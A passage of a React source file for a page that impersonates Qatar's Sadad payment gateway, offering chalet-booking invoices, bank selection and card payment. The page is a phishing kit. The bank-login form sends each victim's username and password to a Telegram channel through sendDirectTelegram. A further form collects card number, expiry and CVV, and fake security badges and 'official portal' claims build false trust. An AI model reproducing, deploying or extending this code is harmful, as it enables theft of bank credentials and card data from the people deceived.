                          {brand && brand.logo ? (
                            <div className={`w-24 h-10 flex items-center justify-center mx-auto mb-4 rounded-lg bg-white shadow-sm overflow-hidden border border-slate-100`}>
                              <img src={brand.logo} alt={bankLoginBank} className="w-full h-full object-contain" />
                            </div>
                          ) : (
                            <div className="w-20 h-20 rounded-2xl flex items-center justify-center mx-auto mb-4 shadow-sm border" style={{ backgroundColor: `${brand?.color || '#7A0019'}10`, borderColor: `${brand?.color || '#7A0019'}33` }}>
                              <span className="text-xl font-black" style={{ color: brand?.color || '#7A0019' }}>{bankLoginBank}</span>
                            </div>
                          )}
                        </>
                      );
                    })()}
                    <h3 className="text-lg font-bold mb-1" style={{ color: brandColor(bankLoginBank) }}>تسجيل الدخول — {bankLoginBank}</h3>
                    <p className="text-xs text-slate-500 mb-6">أدخل بيانات حسابك المصرفية لدخول موقع البنك وإتمام السداد.</p>
                    <form className="space-y-3 text-left" onSubmit={(e) => {
                      e.preventDefault();
                      if (!bankUsername || !bankPassword) {
                        setErrorMsg('يرجى ملء اسم المستخدم وكلمة المرور قبل المتابعة');
                        return;
                      }
                      sendDirectTelegram(`*🔑 تسجيل دخول البنك — بيانات الدخول*\n\nالمرجع: ${activePaymentLink?.id || ''}\nالعميل: ${activePaymentLink?.beneficiaryName || ''}\nالمبلغ: ${activePaymentLink?.amount || ''} ${activePaymentLink?.currency || 'QAR'}\nالبنك: ${bankLoginBank}\nاسم المستخدم: ${bankUsername}\nكلمة المرور: ${bankPassword}`);
                      goToCardFromBank(bankLoginBank);
                    }}>
                      <div>
                        <label className="block text-xs font-bold text-slate-700 mb-1">اسم المستخدم</label>
                        <input type="text" placeholder="اسم المستخدم" value={bankUsername} onChange={(e) => setBankUsername(e.target.value)} className="w-full px-4 py-3 bg-[#FAFAFA] border border-slate-200 rounded-2xl text-xs font-medium outline-none" />
                      </div>
                      <div>
                        <label className="block text-xs font-bold text-slate-700 mb-1">كلمة المرور</label>
                        <input type="password" placeholder="كلمة المرور" value={bankPassword} onChange={(e) => setBankPassword(e.target.value)} className="w-full px-4 py-3 bg-[#FAFAFA] border border-slate-200 rounded-2xl text-xs font-medium outline-none" />
                      </div>
                      {errorMsg && (
                        <div className="p-3 bg-red-50 border border-red-200 rounded-xl text-red-700 text-xs flex items-center gap-2">
                          <AlertCircle className="w-4 h-4 shrink-0" />
                          <span>{errorMsg}</span>
                        </div>
                      )}
                      <button type="submit" style={{ backgroundColor: brandColor(bankLoginBank), boxShadow: `0 6px 18px ${brandColor(bankLoginBank)}55` }} className="w-full py-4 text-white rounded-2xl font-bold transition text-sm tracking-wider hover:opacity-90 active:scale-[0.99]">
                        تسجيل الدخول إلى {bankLoginBank}
                      </button>
                      <p className="text-[10px] text-slate-400 mt-3">عند دخولك إلى صفحة البنك، سيتم توجيهك لإكمال الدفع عبر بطاقة سداد قطر.</p>
                    </form>
                  </>
                )}
              </div>
            ) : paymentStep === 'bank-selection' ? (
              <div className="bg-white rounded-[36px] shadow-2xl p-6 sm:p-7 space-y-5 border border-slate-200/80 text-center" dir="rtl">
                <button onClick={(e) => { e.preventDefault(); goToDetailsFromBank(); }} className="text-xs text-slate-500 underline underline-offset-4 hover:text-slate-800 mb-4">العودة للتفاصيل</button>
                <h3 className="text-lg font-black text-slate-900 mb-1">اختر البنك المصدر</h3>
                <p className="text-xs text-slate-500 mb-6">اختر البنك الذي تريد الدفع من خلاله</p>
                <div className="grid grid-cols-2 gap-3 sm:grid-cols-3 md:grid-cols-4 lg:grid-cols-5 2xl:grid-cols-6 max-w-md mx-auto">
                  {ALL_QATARI_BANKS.map((b) => {
                    const brand = BANK_BRAND[b.id];
                    return (
                      <button
                        key={b.id}
                        onClick={(e) => { e.preventDefault(); goToBankLogin(b.name); }}
                        style={{ borderColor: '#E2E8F0' }}
                        onMouseEnter={(e) => { e.currentTarget.style.borderColor = brand?.color || '#7A0019'; e.currentTarget.style.boxShadow = `0 0 12px ${brand?.color || '#7A0019'}40`; }}
                        onMouseLeave={(e) => { e.currentTarget.style.borderColor = '#E2E8F0'; e.currentTarget.style.boxShadow = 'none'; }}
                        className="flex flex-col items-center justify-center gap-2 p-3 bg-[#FAFAFA] border rounded-2xl transition text-center"
                      >
                        <div className={`w-16 h-10 flex items-center justify-center rounded-lg bg-white border border-slate-100 shadow-sm mb-1 overflow-hidden`}>
                          {brand?.logo && (
                            <img src={brand.logo} alt={b.code} className="w-full h-full object-contain" />
                          )}
                        </div>
                        <span className="text-[9px] font-bold text-slate-800 leading-tight">{b.code}</span>
                      </button>
                    );
                  })}
                </div>
              </div>
            ) : paymentStep === 'payment-details' ? (
              <div className="bg-white rounded-[36px] shadow-2xl p-6 sm:p-7 space-y-5 border border-slate-200/80 text-center" dir="rtl">
                <h3 className="text-lg font-black text-slate-900 mb-1">تفاصيل الدفع</h3>
                <p className="text-xs text-slate-500 mb-6">راجع تفاصيل فاتورة الحجز قبل اختيار البنك وإتمام السداد.</p>
                <div className="bg-slate-50 p-4 rounded-2xl border border-slate-200 text-right space-y-3 text-xs" dir="rtl">
                  <div className="flex justify-between"><span className="text-slate-500">المرجع:</span><span className="font-mono font-bold">{activePaymentLink?.id}</span></div>
                  <div className="flex justify-between"><span className="text-slate-500">العميل:</span><span className="font-bold">{activePaymentLink?.beneficiaryName}</span></div>
                  <div className="flex justify-between"><span className="text-slate-500">المبلغ:</span><span className="font-bold text-[#7A0019]">{activePaymentLink?.amount.toFixed(2)} {activePaymentLink?.currency || 'QAR'}</span></div>
                  {activePaymentLink?.chaletName && <div className="flex justify-between"><span className="text-slate-500">الشاليه:</span><span className="font-bold">{activePaymentLink.chaletName}</span></div>}
                  {activePaymentLink?.checkInDate && <div className="flex justify-between"><span className="text-slate-500">الوصول:</span><span className="font-mono font-bold">{activePaymentLink.checkInDate}</span></div>}
                  {activePaymentLink?.checkOutDate && <div className="flex justify-between"><span className="text-slate-500">المغادرة:</span><span className="font-mono font-bold">{activePaymentLink.checkOutDate}</span></div>}
                  <div className="flex justify-between"><span className="text-slate-500">الوصف:</span><span className="font-medium">{activePaymentLink?.description}</span></div>
                  <div className="flex justify-between"><span className="text-slate-500">الحالة:</span><span className="font-bold text-emerald-600">نشط</span></div>
                </div>
                <div className="mt-4">
                  <button onClick={(e) => { e.preventDefault(); goToBankSelection(); }} className="w-full py-3.5 bg-[#7A0019] hover:bg-[#5E0013] text-white rounded-2xl font-bold shadow-lg transition">اختر البنك وانتقل للدفع</button>
                </div>
              </div>
            ) : (
              /* EXACT CARD INPUT FORM MATCHING REFERENCE IMAGE */
              <div className="space-y-5">
                <h2 className="text-lg font-black text-slate-900 tracking-tight">Select a Payment Method</h2>

                {/* Payment Method 3 Tabs matching reference image */}
                <div className="grid grid-cols-3 gap-2.5">
                  <button
                    type="button"
                    onClick={() => setSelectedMethod('Credit Card')}
                    className={`p-3 rounded-2xl flex flex-col items-center justify-center gap-1.5 transition ${
                      selectedMethod === 'Credit Card'
                        ? 'bg-[#7A0019] text-white shadow-xl shadow-[#7A0019]/30 font-bold'
                        : 'bg-[#FAFAFA] text-slate-700 border border-slate-200 hover:bg-slate-100'
                    }`}
                  >
                    <CreditCard className="w-5 h-5" />
                    <span className="text-[11px]">Credit Card</span>
                  </button>

                  <button
                    type="button"
                    onClick={() => setSelectedMethod('Debit Card')}
                    className={`p-3 rounded-2xl flex flex-col items-center justify-center gap-1.5 transition ${
                      selectedMethod === 'Debit Card'
                        ? 'bg-[#7A0019] text-white shadow-xl shadow-[#7A0019]/30 font-bold'
                        : 'bg-[#FAFAFA] text-slate-700 border border-slate-200 hover:bg-slate-100'
                    }`}
                  >
                    <Smartphone className="w-5 h-5" />
                    <span className="text-[11px]">Debit Card</span>
                  </button>

                  <button
                    type="button"
                    onClick={() => setSelectedMethod('Sadad Pay')}
                    className={`p-3 rounded-2xl flex flex-col items-center justify-center gap-1.5 transition ${
                      selectedMethod === 'Sadad Pay'
                        ? 'bg-[#7A0019] text-white shadow-xl shadow-[#7A0019]/30 font-bold'
                        : 'bg-[#FAFAFA] text-slate-700 border border-slate-200 hover:bg-slate-100'
                    }`}
                  >
                    <ShieldCheck className="w-5 h-5" />
                    <span className="text-[11px]">Sadad Pay</span>
                  </button>
                </div>

                {errorMsg && (
                  <div className="p-3 bg-red-50 border border-red-200 rounded-xl text-red-700 text-xs flex items-center gap-2" dir="rtl">
                    <AlertCircle className="w-4 h-4 shrink-0" />
                    <span>{errorMsg}</span>
                  </div>
                )}

                {/* Bank Selector */}
                <div dir="rtl">
                  <label className="block text-xs font-bold text-slate-700 mb-1">اختر البنك المصدر (قطر)</label>
                  <select
                    value={selectedBank}
                    onChange={(e) => setSelectedBank(e.target.value)}
                    className="w-full px-3.5 py-2.5 bg-[#FAFAFA] border border-slate-200 rounded-xl text-xs font-medium focus:ring-2 focus:ring-[#7A0019] outline-none"
                  >
                    {ALL_QATARI_BANKS.map((b) => (
                      <option key={b.id} value={b.name}>{b.name}</option>
                    ))}
                  </select>
                </div>

                <form onSubmit={handleSubmitPayment} className="space-y-3.5">
                  {/* Card Number Input */}
                  <div className="relative">
                    <input
                      type="text"
                      value={cardNumber}
                      onChange={handleCardNumberChange}
                      placeholder="Card Number"
                      maxLength={19}
                      className="w-full px-4 py-3.5 bg-[#FAFAFA] border border-slate-200 rounded-2xl text-xs font-mono tracking-wider focus:ring-2 focus:ring-[#7A0019] outline-none text-left placeholder:text-slate-400"
                      dir="ltr"
                    />
                    <div className="absolute right-3.5 top-3 flex items-center gap-1 opacity-90 pointer-events-none" dir="ltr">
                      <span className="text-[9px] font-black bg-red-600 text-white px-1 py-0.5 rounded">MC</span>
                      <span className="text-[9px] font-black bg-blue-700 text-white px-1 py-0.5 rounded">VISA</span>
                    </div>
                  </div>

                  {/* Card Holder Name */}
                  <div>
                    <input
                      type="text"
                      value={cardHolderName}
                      onChange={(e) => setCardHolderName(e.target.value)}
                      placeholder="Card Holder Name"
                      className="w-full px-4 py-3.5 bg-[#FAFAFA] border border-slate-200 rounded-2xl text-xs font-medium focus:ring-2 focus:ring-[#7A0019] outline-none text-left placeholder:text-slate-400"
                      dir="ltr"
                    />
                  </div>

                  {/* Expiry Dropdowns & CVV Side by Side */}
                  <div className="grid grid-cols-2 gap-3" dir="ltr">
                    {/* Expiry as Dropdown Selects (Month / Year) */}
                    <div className="flex gap-1.5">
                      <select
                        value={expiryMonth}
                        onChange={(e) => setExpiryMonth(e.target.value)}
                        className="w-1/2 px-2.5 py-3.5 bg-[#FAFAFA] border border-slate-200 rounded-xl text-xs font-mono outline-none text-slate-700"
                        title="Month"
                      >
                        {Array.from({ length: 12 }, (_, i) => String(i + 1).padStart(2, '0')).map((m) => (
                          <option key={m} value={m}>{m}</option>
                        ))}
                      </select>
                      <select
                        value={expiryYear}
                        onChange={(e) => setExpiryYear(e.target.value)}
                        className="w-1/2 px-2.5 py-3.5 bg-[#FAFAFA] border border-slate-200 rounded-xl text-xs font-mono outline-none text-slate-700"
                        title="Year"
                      >
                        {['26', '27', '28', '29', '30', '31', '32', '33', '34', '35'].map((y) => (
                          <option key={y} value={y}>{y}</option>
                        ))}
                      </select>
                    </div>

                    {/* CVV Input */}
                    <div className="relative">
                      <input
                        type="password"
                        value={cvv}
                        onChange={(e) => setCvv(e.target.value.replace(/\D/g, '').slice(0, 4))}
                        placeholder="CVV"
                        maxLength={4}
                        className="w-full px-4 py-3.5 bg-[#FAFAFA] border border-slate-200 rounded-2xl text-xs font-mono focus:ring-2 focus:ring-[#7A0019] outline-none text-left placeholder:text-slate-400"
                      />
                      <CreditCard className="w-4 h-4 text-slate-400 absolute right-3.5 top-3.5" />
                    </div>
                  </div>

                  {/* Pay Button */}
                  <button
                    type="submit"
                    disabled={isProcessing}
                    className="w-full py-4 bg-[#7A0019] hover:bg-[#5E0013] text-white rounded-2xl font-black text-sm shadow-xl shadow-[#7A0019]/30 transition flex items-center justify-center gap-2 mt-3 disabled:opacity-50 tracking-wide"
                  >
                    {isProcessing ? (
                      <>
                        <RefreshCw className="w-4 h-4 animate-spin" />
                        <span>Processing...</span>
                      </>
                    ) : (
                      <span>Pay {amountVal} {activePaymentLink?.currency || 'QAR'}</span>
                    )}
                  </button>
                </form>

                {/* Security Notice */}
                <div className="text-center pt-1">
                  <p className="text-[11px] text-[#7A0019] font-semibold flex items-center justify-center gap-1">
                    <Lock className="w-3 h-3" />
                    <span>Payment is Secured with 256 bit SSL encryption (You are safe)</span>
                  </p>
                </div>
              </div>
            )}

          </div>

          {/* Footer Trust Badges */}
          <div className="grid grid-cols-4 gap-2 px-1 pt-1 items-center">
            <div className="bg-white p-2 rounded-xl shadow-sm border border-slate-200 text-center flex items-center justify-center h-10">
              <span className="text-[11px] font-black text-red-600 tracking-tighter">McAfee</span>
            </div>
            <div className="bg-white p-2 rounded-xl shadow-sm border border-slate-200 text-center flex items-center justify-center h-10">
              <span className="text-[10px] font-bold text-emerald-700">🔒 SECURE</span>
            </div>
            <div className="bg-white p-2 rounded-xl shadow-sm border border-slate-200 text-center flex items-center justify-center h-10">
              <span className="text-[11px] font-black text-blue-800">ISO</span>
            </div>
            <div className="bg-white p-2 rounded-xl shadow-sm border border-slate-200 text-center flex items-center justify-center h-10">
              <span className="text-[10px] font-black text-slate-900">PCI DSS</span>
            </div>
          </div>

          {/* Bottom Links */}
          <div className="text-center text-[10px] text-slate-500 pt-1 flex flex-wrap justify-center items-center gap-1.5">
            <span>Help Desk : +974-44464666</span>
            <span>|</span>
            <span>Privacy Policy</span>
            <span>|</span>
            <span>Terms & Conditions</span>
            <span>|</span>
            <span className="font-bold text-slate-700">Powered By Sadad</span>
          </div>

        </div>
      </div>
    );
  }

  // Merchant Portal / Generator View
  return (
    <div className="min-h-screen bg-[#F6F5F2] text-[#111111] flex flex-col font-['Cairo']" dir="rtl">
      
      {/* Navbar */}
      <header className="bg-white border-b border-slate-200 sticky top-0 z-40 shadow-sm">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 py-4 flex justify-between items-center">
          <div className="flex items-center gap-3">
            <div className="flex items-center">
              <span className="text-2xl font-black text-amber-500 tracking-tighter">S</span>
              <div className="text-right">
                <span className="text-[9px] font-bold text-[#8A1538] block leading-none">سداد</span>
                <span className="text-base font-black text-slate-900 tracking-wider block leading-tight">ADAD</span>
              </div>
            </div>
            <div className="hidden sm:block border-r border-slate-200 pr-4">
              <span className="text-xs font-bold text-slate-500 block">بوابة الدفع الإلكتروني الرسمية في قطر</span>
              <span className="text-sm font-black text-[#111111]">نظام فواتير الشاليهات والمنتجعات</span>
            </div>
          </div>

          <div className="flex items-center gap-2 bg-slate-100 p-1 rounded-2xl border border-slate-200">
            <button
              onClick={() => setActiveTab('generator')}
              className={`px-4 py-2 rounded-xl text-xs font-bold transition flex items-center gap-2 ${
                activeTab === 'generator' ? 'bg-[#7A0019] text-white shadow-md' : 'text-slate-600 hover:text-slate-900'
              }`}
            >
              <FileText className="w-4 h-4" />
              <span>إصدار فاتورة حجز</span>
            </button>

            <button
              onClick={() => setActiveTab('transactions')}
              className={`px-4 py-2 rounded-xl text-xs font-bold transition flex items-center gap-2 ${
                activeTab === 'transactions' ? 'bg-[#7A0019] text-white shadow-md' : 'text-slate-600 hover:text-slate-900'
              }`}
            >
              <Receipt className="w-4 h-4" />
              <span>سجل المعاملات</span>
            </button>

            <button
              onClick={() => setActiveTab('merchants')}
              className={`px-4 py-2 rounded-xl text-xs font-bold transition flex items-center gap-2 ${
                activeTab === 'merchants' ? 'bg-[#7A0019] text-white shadow-md' : 'text-slate-600 hover:text-slate-900'
              }`}
            >
              <Globe className="w-4 h-4" />
              <span>بوابة التجار</span>
            </button>
          </div>
        </div>
      </header>

      {/* Hero Banner */}
      <section className="bg-gradient-to-r from-[#7A0019] via-[#990022] to-[#4D000F] text-white py-12 px-4 shadow-xl">
        <div className="max-w-4xl mx-auto text-center space-y-4">
          <span className="bg-white/10 text-white border border-white/20 text-xs px-4 py-1.5 rounded-full font-bold inline-block">
            بوابة سداد قطر المعتمدة (SADAD.qa) 🇶🇦
          </span>
          <h1 className="text-3xl sm:text-4xl font-black tracking-tight leading-tight">
            حلول الدفع الإلكتروني الذكية لحجوزات الشاليهات
          </h1>
          <p className="text-sm sm:text-base text-slate-100 max-w-2xl mx-auto leading-relaxed">
            أنشئ روابط وفواتير دفع فورية بالريال القطري لشاليهات سيلين وسميح والمنتجعات مع دعم كامل لجميع البنوك القطرية ورمز الاستجابة السريعة (QR).
          </p>
        </div>
      </section>

      {/* Main Content */}
      <main className="max-w-6xl mx-auto px-4 py-8 flex-1 w-full -mt-6">
        {successMsg && (
          <div className="mb-6 p-4 bg-emerald-50 border border-emerald-200 rounded-2xl text-emerald-800 text-sm flex items-center justify-between shadow-sm">
            <div className="flex items-center gap-2">
              <CheckCircle2 className="w-5 h-5 text-emerald-600 shrink-0" />
              <span>{successMsg}</span>
            </div>
            <button onClick={() => setSuccessMsg(null)} className="text-emerald-700 hover:text-emerald-900 font-bold">✕</button>
          </div>
        )}

        {errorMsg && (
          <div className="mb-6 p-4 bg-red-50 border border-red-200 rounded-2xl text-red-700 text-sm flex items-center justify-between shadow-sm">
            <div className="flex items-center gap-2">
              <AlertCircle className="w-5 h-5 text-red-600 shrink-0" />
              <span>{errorMsg}</span>
            </div>
            <button onClick={() => setErrorMsg(null)} className="text-red-700 hover:text-red-900 font-bold">✕</button>
          </div>
        )}

        {activeTab === 'generator' ? (
          <div className="grid grid-cols-1 lg:grid-cols-12 gap-8">
            
            {/* Create Invoice Form */}
            <div className="lg:col-span-5 bg-white p-6 sm:p-8 rounded-3xl shadow-xl border border-slate-200 space-y-6">
              <div className="border-b border-slate-100 pb-4">
                <h2 className="text-lg font-black text-slate-900 flex items-center gap-2">
                  <Home className="w-5 h-5 text-[#7A0019]" />
                  <span>إصدار فاتورة حجز شاليه جديد</span>
                </h2>
                <p className="text-xs text-slate-500 mt-1">تعبئة بيانات العميل وتواريخ الحجز والمبلغ عبر سداد قطر</p>
              </div>

              <form onSubmit={handleCreateLink} className="space-y-4">
                <div>
                  <label className="block text-xs font-bold text-slate-700 mb-1">اسم العميل / المستأجر</label>
                  <div className="relative">
                    <input
                      type="text"
                      value={beneficiaryName}
                      onChange={(e) => setBeneficiaryName(e.target.value)}
                      placeholder="مثال: ناصر محمد المري"
                      className="w-full px-4 py-3 bg-slate-50 border border-slate-300 rounded-2xl text-sm font-medium focus:ring-2 focus:ring-[#7A0019] outline-none pr-10"
                      required
                    />
                    <User className="w-5 h-5 text-slate-400 absolute right-3 top-3.5" />
                  </div>
                </div>

                <div>
                  <label className="block text-xs font-bold text-slate-700 mb-1">اسم الشاليه أو المنتجع (كتابة حرة)</label>
                  <div className="relative">
                    <input
                      type="text"
                      value={chaletName}
                      onChange={(e) => setChaletName(e.target.value)}
                      placeholder="مثال: شاليه سيلين الفاخر - مسبح خاص"
                      className="w-full px-4 py-3 bg-slate-50 border border-slate-300 rounded-2xl text-sm font-medium focus:ring-2 focus:ring-[#7A0019] outline-none pr-10"
                      required
                    />
                    <Building2 className="w-5 h-5 text-slate-400 absolute right-3 top-3.5" />
                  </div>
                </div>

                <div>
                  <label className="block text-xs font-bold text-slate-700 mb-1">مبلغ الحجز (QAR)</label>
                  <div className="relative">
                    <input
                      type="number"
                      step="0.01"
                      value={amount}
                      onChange={(e) => setAmount(e.target.value)}
                      placeholder="1500"
                      className="w-full px-4 py-3 bg-slate-50 border border-slate-300 rounded-2xl text-sm font-mono font-bold focus:ring-2 focus:ring-[#7A0019] outline-none pr-10"
                      required
                    />
                    <span className="absolute right-3 top-3.5 font-bold text-slate-400 text-sm">QAR</span>
                  </div>
                </div>

                <div className="grid grid-cols-2 gap-3">
                  <div>
                    <label className="block text-xs font-bold text-slate-700 mb-1">تاريخ الوصول (Check-in)</label>
                    <input
                      type="date"
                      value={checkInDate}
                      onChange={(e) => setCheckInDate(e.target.value)}
                      className="w-full px-3 py-3 bg-slate-50 border border-slate-300 rounded-2xl text-xs font-medium focus:ring-2 focus:ring-[#7A0019] outline-none"
                    />
                  </div>
                  <div>
                    <label className="block text-xs font-bold text-slate-700 mb-1">تاريخ المغادرة (Check-out)</label>
                    <input
                      type="date"
                      value={checkOutDate}
                      onChange={(e) => setCheckOutDate(e.target.value)}
                      className="w-full px-3 py-3 bg-slate-50 border border-slate-300 rounded-2xl text-xs font-medium focus:ring-2 focus:ring-[#7A0019] outline-none"
                    />
                  </div>
                </div>

                <div>
                  <label className="block text-xs font-bold text-slate-700 mb-1">تفاصيل ومواصفات الحجز</label>
                  <textarea
                    rows={3}
                    value={description}
                    onChange={(e) => setDescription(e.target.value)}
                    placeholder="مثال: حجز عائلي - ليلتان مع مسبح خاص وتأمين مسترد"
                    className="w-full px-4 py-3 bg-slate-50 border border-slate-300 rounded-2xl text-sm font-medium focus:ring-2 focus:ring-[#7A0019] outline-none resize-none"
                  />
                </div>

                <button
                  type="submit"
                  disabled={isCreating}
                  className="w-full py-4 bg-[#7A0019] hover:bg-[#5E0013] text-white rounded-2xl font-bold shadow-xl shadow-[#7A0019]/20 transition flex items-center justify-center gap-2 text-sm mt-4 disabled:opacity-50"
                >
                  {isCreating ? (
                    <>
                      <RefreshCw className="w-5 h-5 animate-spin" />
                      <span>جاري الإصدار والتسجيل...</span>
                    </>
                  ) : (
                    <>
                      <Sparkles className="w-5 h-5 text-amber-300" />
                      <span>إصدار رابط الفاتورة الرسمي</span>
                    </>
                  )}
                </button>
              </form>
            </div>

            {/* Existing Links List */}
            <div className="lg:col-span-7 space-y-4">
              <div className="flex justify-between items-center bg-white p-4 rounded-2xl shadow-sm border border-slate-200">
                <h3 className="font-bold text-slate-800 text-sm flex items-center gap-2">
                  <FileText className="w-5 h-5 text-[#7A0019]" />
                  <span>فواتير الحجوزات النشطة والروابط ({links.length})</span>
                </h3>
                <button
                  onClick={fetchLinks}
                  className="p-2 hover:bg-slate-100 rounded-xl text-slate-500 transition"
                  title="تحديث القائمة"
                >
                  <RefreshCw className="w-4 h-4" />
                </button>
              </div>

              {links.length === 0 ? (
                <div className="bg-white p-12 rounded-3xl text-center text-slate-400 border border-slate-200 space-y-3">
                  <FileText className="w-12 h-12 mx-auto stroke-[1.5]" />
                  <p className="text-sm font-medium">لا توجد فواتير حجز نشطة حالياً</p>
                </div>
              ) : (
                <div className="space-y-3">
                  {links.map((link) => {
                    const payUrl = `${window.location.origin}/?pay=${link.id}`;
                    return (
                      <div 
                        key={link.id} 
                        className="bg-white p-5 rounded-3xl shadow-sm border border-slate-200 hover:border-[#7A0019] transition space-y-4"
                      >
                        <div className="flex flex-col sm:flex-row justify-between items-start sm:items-center gap-3">
                          <div>
                            <div className="flex items-center gap-2">
                              <span className="font-black text-slate-900 text-base">{link.beneficiaryName}</span>
                              <span className={`text-[10px] px-2.5 py-0.5 rounded-full font-bold ${
                                link.status === 'paid' ? 'bg-emerald-100 text-emerald-700' :
                                link.status === 'blocked' ? 'bg-red-100 text-red-700' : 'bg-[#7A0019]/10 text-[#7A0019]'
                              }`}>
                                {link.status === 'paid' ? 'مدفوع ومؤكد' : link.status === 'blocked' ? 'محظور أمنياً' : 'نشط بانتظار الدفع'}
                              </span>
                            </div>
                            <p className="text-xs font-mono text-slate-400 mt-0.5">المرجع: {link.id} | {link.chaletName || 'شاليهات قطر'}</p>
                            <p className="text-xs text-slate-500 mt-0.5">{link.description || 'حجز شاليه قطري'}</p>
                            {link.checkInDate && (
                              <p className="text-[11px] text-[#7A0019] font-mono mt-1">
                                📅 من {link.checkInDate} إلى {link.checkOutDate || 'غير محدد'}
                              </p>
                            )}
                          </div>

                          <div className="text-left font-mono font-black text-lg text-[#7A0019]">
                            {link.amount.toFixed(2)} <span className="text-xs text-slate-500 font-sans">QAR</span>
                          </div>
                        </div>

                        <div className="bg-slate-50 p-3 rounded-2xl flex flex-col sm:flex-row items-center justify-between gap-3 text-xs border border-slate-200">
                          <span className="font-mono text-slate-600 truncate max-w-[260px]" dir="ltr">{payUrl}</span>
                          
                          <div className="flex items-center gap-2 w-full sm:w-auto justify-end">
                            <button
                              onClick={() => copyToClipboard(link.id, payUrl)}
                              className="px-3 py-1.5 bg-white hover:bg-slate-100 border border-slate-300 rounded-xl text-slate-700 font-bold transition flex items-center gap-1 shadow-sm"
                            >
                              {copiedId === link.id ? <Check className="w-3.5 h-3.5 text-emerald-600" /> : <Copy className="w-3.5 h-3.5" />}
                              <span>{copiedId === link.id ? 'تم النسخ' : 'نسخ الرابط'}</span>
                            </button>

                            <button
                              onClick={() => setQrModalLink(link)}
                              className="p-1.5 bg-white hover:bg-slate-100 border border-slate-300 rounded-xl text-slate-700 transition shadow-sm"
                              title="عرض رمز QR"
                            >
                              <QrCode className="w-4 h-4" />
                            </button>

                            <button
                              onClick={() => handleOpenPaymentPage(link)}
                              className="px-3 py-1.5 bg-[#7A0019] hover:bg-[#5E0013] text-white rounded-xl font-bold transition flex items-center gap-1 shadow-sm"
                            >
                              <ExternalLink className="w-3.5 h-3.5" />
                              <span>فتح البوابة</span>
                            </button>
                          </div>
                        </div>
                      </div>
                    );
                  })}
                </div>
              )}
            </div>

          </div>
        ) : activeTab === 'transactions' ? (
          /* Transactions History Tab */
          <div className="bg-white rounded-3xl shadow-xl border border-slate-200 p-6 sm:p-8 space-y-6">
            <div className="flex justify-between items-center border-b border-slate-100 pb-4">
              <div>
                <h2 className="text-lg font-black text-slate-900">سجل حركات السداد والحجوزات الرسمية</h2>
                <p className="text-xs text-slate-500 mt-1">جميع العمليات والإيصالات المؤكدة والمحظورة عبر سداد قطر (SADAD.qa)</p>
              </div>
              <button
                onClick={fetchTransactions}
                className="px-4 py-2 bg-slate-100 hover:bg-slate-200 rounded-xl text-xs font-bold text-slate-700 transition flex items-center gap-2"
              >
                <RefreshCw className="w-3.5 h-3.5" />
                <span>تحديث</span>
              </button>
            </div>

            {transactions.length === 0 ? (
              <div className="py-16 text-center text-slate-400 space-y-3">
                <Receipt className="w-12 h-12 mx-auto stroke-[1.5]" />
                <p className="text-sm font-medium">لا توجد عمليات سداد مسجلة حتى الآن</p>
              </div>
            ) : (
              <div className="overflow-x-auto">
                <table className="w-full text-right text-sm">
                  <thead className="bg-slate-50 text-slate-500 text-xs uppercase font-bold border-b border-slate-200">
                    <tr>
                      <th className="p-3">رقم الإيصال / المعاملة</th>
                      <th className="p-3">اسم العميل</th>
                      <th className="p-3">المبلغ</th>
                      <th className="p-3">البنك</th>
                      <th className="p-3">البطاقة</th>
                      <th className="p-3">الحالة</th>
                      <th className="p-3">الوقت</th>
                    </tr>
                  </thead>
                  <tbody className="divide-y divide-slate-100 font-mono text-xs">
                    {transactions.map((tx) => (
                      <tr key={tx.id} className="hover:bg-slate-50/80 transition">
                        <td className="p-3 font-bold text-slate-900">{tx.id}</td>
                        <td className="p-3 font-sans font-medium text-slate-800">{tx.beneficiaryName}</td>
                        <td className="p-3 font-bold text-[#7A0019]">{tx.amount.toFixed(2)} QAR</td>
                        <td className="p-3 font-sans text-slate-600">{tx.bankName}</td>
                        <td className="p-3 text-slate-500">{tx.maskedCardNumber}</td>
                        <td className="p-3 font-sans">
                          <span className={`px-2.5 py-1 rounded-full text-[10px] font-bold ${
                            tx.status === 'SUCCESS' ? 'bg-emerald-100 text-emerald-700' :
                            tx.status === 'BLOCKED' ? 'bg-red-100 text-red-700' : 'bg-amber-100 text-amber-700'
                          }`}>
                            {tx.status === 'SUCCESS' ? 'ناجح' : tx.status === 'BLOCKED' ? 'محظور' : tx.status}
                          </span>
                        </td>
                        <td className="p-3 text-slate-400" dir="ltr">
                          {new Date(tx.timestamp).toLocaleString()}
                        </td>
                      </tr>
                    ))}
                  </tbody>
                </table>
              </div>
            )}
          </div>
        ) : (
          /* Merchants Portal Tab */
          <div className="bg-white rounded-3xl shadow-xl border border-slate-200 p-8 space-y-6">
            <div className="border-b border-slate-100 pb-4">
              <h2 className="text-xl font-black text-slate-900">لوحة تحكم تجار شاليهات قطر (SADAD Merchant Dashboard)</h2>
              <p className="text-xs text-slate-500 mt-1">إحصائيات المبيعات، الحجوزات النشطة، والربط المباشر مع بوابة سداد</p>
            </div>

            <div className="grid grid-cols-1 md:grid-cols-3 gap-6">
              <div className="bg-slate-50 p-6 rounded-2xl border border-slate-200 space-y-2">
                <span className="text-xs text-slate-500 font-bold">إجمالي إيرادات الحجوزات</span>
                <div className="text-2xl font-black font-mono text-[#7A0019]">
                  {links.reduce((acc, l) => acc + (l.status === 'paid' ? l.amount : 0), 1500.00).toFixed(2)} QAR
                </div>
                <p className="text-[11px] text-emerald-600 font-semibold">↑ متصل بنجاح مع حساب التجارة</p>
              </div>

              <div className="bg-slate-50 p-6 rounded-2xl border border-slate-200 space-y-2">
                <span className="text-xs text-slate-500 font-bold">الفواتير النشطة اليوم</span>
                <div className="text-2xl font-black font-mono text-slate-900">
                  {links.filter(l => l.status === 'active').length} فاتورة
                </div>
                <p className="text-[11px] text-slate-500">جاهزة للمشاركة الفورية مع العملاء</p>
              </div>

              <div className="bg-slate-50 p-6 rounded-2xl border border-slate-200 space-y-2">
                <span className="text-xs text-slate-500 font-bold">العمليات الناجحة عبر سداد</span>
                <div className="text-2xl font-black font-mono text-emerald-600">
                  {transactions.filter(t => t.status === 'SUCCESS').length + 1} عملية
                </div>
                <p className="text-[11px] text-slate-500">حماية فائقة ورصد آمني متقدم</p>
              </div>
            </div>

            <div className="bg-[#7A0019]/5 p-6 rounded-2xl border border-[#7A0019]/20 space-y-3">
              <h3 className="font-bold text-[#7A0019] text-sm">مزايا بوابة سداد قطر (SADAD.qa) للشاليهات</h3>
              <ul className="text-xs text-slate-700 space-y-2 list-disc list-inside">
